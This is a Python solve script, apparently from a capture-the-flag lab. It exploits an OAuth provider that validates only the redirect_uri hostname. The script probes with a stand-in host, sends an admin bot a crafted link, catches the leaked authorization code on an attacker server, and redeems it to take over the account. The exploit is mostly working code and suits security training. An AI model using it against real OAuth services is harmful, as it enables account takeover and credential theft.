"""37 OAuth: the provider only checks the redirect_uri HOSTNAME, so a URI on the same host
but a different port (our server) receives the victim's authorization code."""
from urllib.parse import urlencode
import requests
from common import BASE, ATTACKER, step, show, admin_bot, wait_for_log, reset_attacker, find_flag, done

reset_attacker()
AUTH = f"{BASE}/oauth/provider/authorize"

step("Probe redirect_uri validation with OUR OWN provider account (player)")
me = {"provider_user": "player"}
for uri in ["http://evil.example/cb", "http://localhost:5000/other", f"{ATTACKER}/collect"]:
    r = requests.get(AUTH, params={"client_id": "shop", "redirect_uri": uri},
                     cookies=me, allow_redirects=False)
    print(f"    {uri:32} -> {r.status_code} {r.headers.get('Location', r.text)[:70]}")
step("Hostname 'localhost' is all that's checked: port and path are free -> our server is allowed")
link = AUTH + "?" + urlencode({"client_id": "shop", "redirect_uri": f"{ATTACKER}/collect", "state": "x"})
show("malicious link", link)
show("bot", admin_bot("37", link))
hit = wait_for_log(lambda e: "code" in e["args"])
show("leaked", hit)
code = hit["args"]["code"]

step("Redeem the stolen code at the legitimate client callback")
s = requests.Session()
show("callback", s.get(f"{BASE}/oauth/client/callback", params={"code": code}).text)
r = s.get(f"{BASE}/oauth/client/me")
show("me", r.json())
done(find_flag(r.text))
